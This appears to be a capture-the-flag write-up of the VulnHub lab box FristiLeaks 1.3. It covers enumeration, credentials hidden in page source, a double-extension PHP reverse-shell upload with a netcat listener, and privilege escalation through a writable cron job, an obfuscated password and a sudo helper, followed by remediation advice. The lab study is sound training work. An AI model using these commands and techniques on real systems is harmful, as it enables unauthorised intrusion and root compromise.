# FristiLeaks 1.3

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-14 |
| **Techniques** | Enumeration, File Upload, Web Shell, Reverse Shell, Privilege Escalation, Credential Reuse |
| **Tools** | nmap, netcat |

> **FristiLeaks 1.3** (VulnHub, Linux) — a beginner CentOS box. Foothold through a hidden `/fristi` admin panel with credentials hidden in the page source (a base64 image plus a commented username), then a double-extension file upload (`.php.png`) for a reverse shell as apache. Root came in three privilege-escalation hops: a writable privileged cron job (apache → admin), decoding a home-grown obfuscated password (admin → fristigod), and a setuid-root sudo helper (fristigod → root).

## Target & scope

- **Target:** `192.168.56.254` (VirtualBox host-only network; VulnHub FristiLeaks 1.3).
- **Goal:** get root and read the flag. Black-box, single host.

## Enumeration

```bash
sudo nmap -sS -sV -p- 192.168.56.254
```

One service is open:

```txt
80/tcp open  http  Apache httpd 2.2.15 ((CentOS) DAV/2 PHP/5.3.3)
```

The landing page nudges toward the word **fristi**, and `/fristi` is a login portal.

## Foothold — credentials hidden in the page source

- **Username:** an HTML comment names the user `eezeepz`.
- **Password:** a base64 blob in the source decodes to an image showing: `keKkeKKeKKeKkEkkEk`.

## Exploitation — file upload → reverse shell

The upload form only accepts image extensions. A **double extension** slips a PHP payload past: `test.php.png`.

1. Upload a PHP reverse shell named `test.php.png`.
2. Start a listener: `nc -lvnp 4444`
3. Browse to the uploaded file to trigger it.

Shell as **apache**. TTY upgrade:

```bash
python -c 'import pty;pty.spawn("/bin/bash")'
```

## Privilege escalation

Three hops to root.

### 1. apache → admin (writable privileged cron)

A cron runs `/tmp/runthis` every minute **as admin**. I used it to mint a setuid copy of bash:

```bash
echo "/home/admin/cat /bin/bash > /tmp/bash" > /tmp/runthis
echo "/home/admin/chmod 4777 /tmp/bash" >> /tmp/runthis
```

After a minute:

```bash
/tmp/bash -p
# effective UID is now admin
```

### 2. admin → fristigod (decoding an obfuscated password)

Encoding is **base64, then reverse, then rot13**. Decoding:

```txt
=RFn0AKnlMHMPIzpyuTI0ITG  ->  LetThereBeFristi!
```

```bash
su fristigod        # password: LetThereBeFristi!
```

### 3. fristigod → root (setuid-root sudo helper)

```bash
sudo -l
# (fristi : ALL) /var/fristigod/.secret_admin_stuff/doCom
```

```bash
sudo -u fristi /var/fristigod/.secret_admin_stuff/doCom /bin/bash
# -> root
```

## Proof

The prompt drops to `bash-4.1#` — root. The flag file lives under `/root/`.

## Remediation

- Don't hide credentials in client-side source.
- Enforce a real upload allowlist: validate the **final** extension, never execute files from the upload directory.
- Never let a privileged cron execute a world-writable file.
- Home-grown obfuscation is not encryption.
- A setuid-root helper that runs arbitrary commands is instant root.

## Lessons & what I looked up

- **Read the page source first.** Both the username and password were in the HTML.
- **Double-extension upload bypass.** `.php.png` defeats a naive check while still executing as PHP.
- **A writable, privileged cron is a privesc.** New vector versus sudo/SUID/kernel.
- **setuid + sudo = root.**

---

Related: Concept: Insecure File Upload · Concept: Shells (Bind, Reverse & Listeners) · Concept: Linux Privilege Escalation
